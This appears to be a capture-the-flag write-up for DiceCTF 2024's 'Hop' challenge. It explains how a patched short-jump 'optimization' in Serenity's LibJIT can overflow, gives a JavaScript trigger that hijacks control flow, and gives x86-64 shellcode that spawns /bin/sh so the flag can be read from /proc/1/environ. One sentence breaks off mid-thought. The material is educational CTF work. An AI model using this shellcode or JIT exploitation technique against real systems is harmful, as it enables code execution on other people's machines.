# Hop

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D3A018F2948770DC`
> Repository: dicegang/dicectf-quals-2024-challenges
> Original path: pwn/hop/README.md
> Source: https://github.com/dicegang/dicectf-quals-2024-challenges/blob/d7f5441edb95f3a98cb49e61b1a608938dacb2a0/pwn/hop/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Dicectf Quals 2024 Challenges
**Difficulty:** 

## Description

The provided patch adds an 'optimization' to the Serenity LibJIT compiler (used by the JS engine when the env var LIBJS_JIT is set). When codegenning jumps, if the the offset between the current instruction and the target is within the range of a signed 8 bit int, it will be encoded as a short jump (followed by a 3 byte nop lol).

## Concept

The provided patch adds an 'optimization' to the Serenity LibJIT compiler (used by the JS engine when the env var LIBJS_JIT is set). When codegenning jumps, if the the offset between the current instruction and the target is within the range of a signed 8 bit int, it will be encoded as a short jump (followed by a 3 byte nop lol).

## Objective

Reproduce the documented solution for Hop and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploit
- Shellcoding

## Tools

docker

## Phases

### exploitation: Exploit

With some experimentation, we can generate a series of operations that both trigger the overflow and causes control flow to fall into a controllable location. There are probably many sequences that work here, but I found a switch with a single (not-taken) case with lots of padding and a default (taken) with a small amount of padding and a break. The break attempts to short jump to the end of the switch construct but instead overflows, falling back to within it. In this case it falls back to the

```js
switch (2) {
    case 1:
        0xaa; 0xbb; 0xcc;
        5.896445725132126e-306;
        0xdd; 0xee; "pad"; "pad";
        break;
    default:
        "pad"; typeof([0xff]);
        break;
}
```

### exploitation: Shellcoding

We can now write arbritrary shellcode - each instruction must be at most 6 bytes, followed by a jmp +6 to the next instruction. I have included a script to encode the following: The flag is in an environment variable, but we passed NULL so the environment is not inherited. We can just cat /proc/1/environ in Docker to read the initial env vars including the flag.

```py
mov edi, "/bin"             ; edi = "/bin"
mov edx, "/sh\x00"          ; edx = "/sh\x00"
shl rdx, 32; nop            ; rdx = "/bin\x00\x00\x00\x00"
or rdi, rdx; push rdi; nop  ; push(rdi = '/bin/sh\x00'); 
mov rdi, rsp; xor eax, eax  ; rdi = "/bin/sh\x00", eax = 0
mov al, 59; xor esi, esi    ; al = SYS_execve, esi = NULL
xor edx, edx; syscall       ; syscall(SYS_execve, "/bin/sh\x00", NULL, NULL)
```

## Source

- Repository: `dicegang/dicectf-quals-2024-challenges`
- Path: `pwn/hop/README.md`
- Commit: `d7f5441edb95f3a98cb49e61b1a608938dacb2a0`
- URL: https://github.com/dicegang/dicectf-quals-2024-challenges/blob/d7f5441edb95f3a98cb49e61b1a608938dacb2a0/pwn/hop/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
